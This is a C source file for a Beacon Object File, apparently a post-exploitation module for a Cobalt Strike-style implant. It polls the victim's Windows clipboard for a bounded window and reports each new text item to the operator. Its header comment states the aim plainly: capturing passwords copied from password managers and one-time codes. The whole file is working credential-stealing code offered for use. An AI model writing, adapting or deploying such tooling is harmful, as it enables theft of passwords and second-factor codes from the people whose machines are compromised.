/*
 * bof-clipboard-monitor [seconds] [interval-ms] [max-items]
 *
 * Poll the clipboard for a bounded period and print text that was not seen
 * before.  Unlike bof-clipboard (one snapshot), this is intended to catch
 * passwords copied from a password manager or a one-time code during the
 * observation window.
 *
 * The BOF blocks the agent for the requested duration.  Keep windows short.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

static void sanitize(char *s)
{
    int i;
    for (i = 0; s[i]; i++) {
        if (s[i] == '\r' || s[i] == '\n' || s[i] == '\t')
            s[i] = ' ';
    }
    bof_trim(s);
}

static int read_clipboard(char *out, int outsz)
{
    HANDLE h;
    int ok = 0;

    out[0] = 0;
    if (!USER32$OpenClipboard(NULL)) return -1;
    if (USER32$IsClipboardFormatAvailable(CF_UNICODETEXT)) {
        h = USER32$GetClipboardData(CF_UNICODETEXT);
        if (h) {
            wchar_t *w = (wchar_t *)KERNEL32$GlobalLock(h);
            if (w) {
                bof_w2a(w, out, outsz);
                KERNEL32$GlobalUnlock(h);
                ok = 1;
            }
        }
    } else if (USER32$IsClipboardFormatAvailable(CF_TEXT)) {
        h = USER32$GetClipboardData(CF_TEXT);
        if (h) {
            char *a = (char *)KERNEL32$GlobalLock(h);
            if (a) {
                bof_strncpy(out, a, outsz);
                KERNEL32$GlobalUnlock(h);
                ok = 1;
            }
        }
    }
    USER32$CloseClipboard();
    if (ok) sanitize(out);
    return ok;
}

void go(char *args, int alen)
{
    datap parser;
    char *sp = "", *ip = "", *mp = "";
    int slen = 0, ilen = 0, mlen = 0;
    int seconds = 30, interval = 500, max = 20;
    ULONGLONG end;
    char prev[2048], cur[2048];
    int seen = 0;

    BeaconDataParse(&parser, args, alen);
    sp = BeaconDataExtract(&parser, &slen);
    ip = BeaconDataExtract(&parser, &ilen);
    mp = BeaconDataExtract(&parser, &mlen);
    if (sp && sp[0]) seconds = bof_atoi(sp);
    if (ip && ip[0]) interval = bof_atoi(ip);
    if (mp && mp[0]) max = bof_atoi(mp);
    if (seconds <= 0 || seconds > 600) seconds = 30;
    if (interval < 100 || interval > 10000) interval = 500;
    if (max <= 0 || max > 100) max = 20;

    BeaconPrintf(CALLBACK_OUTPUT,
                 "================ clipboard monitor: %d s, %d ms ================\n",
                 seconds, interval);

    prev[0] = 0;
    end = KERNEL32$GetTickCount64() + (ULONGLONG)seconds * 1000ULL;
    while (KERNEL32$GetTickCount64() < end && seen < max) {
        if (read_clipboard(cur, sizeof(cur)) == 1 && cur[0] &&
            bof_strcmp(cur, prev) != 0) {
            BeaconPrintf(CALLBACK_OUTPUT, "[%llu ms] %s\n",
                         (unsigned long long)KERNEL32$GetTickCount64(), cur);
            bof_strncpy(prev, cur, sizeof(prev));
            seen++;
        }
        KERNEL32$Sleep((DWORD)interval);
    }

    BeaconPrintf(CALLBACK_OUTPUT, "\n[*] %d new clipboard item(s)\n", seen);
}
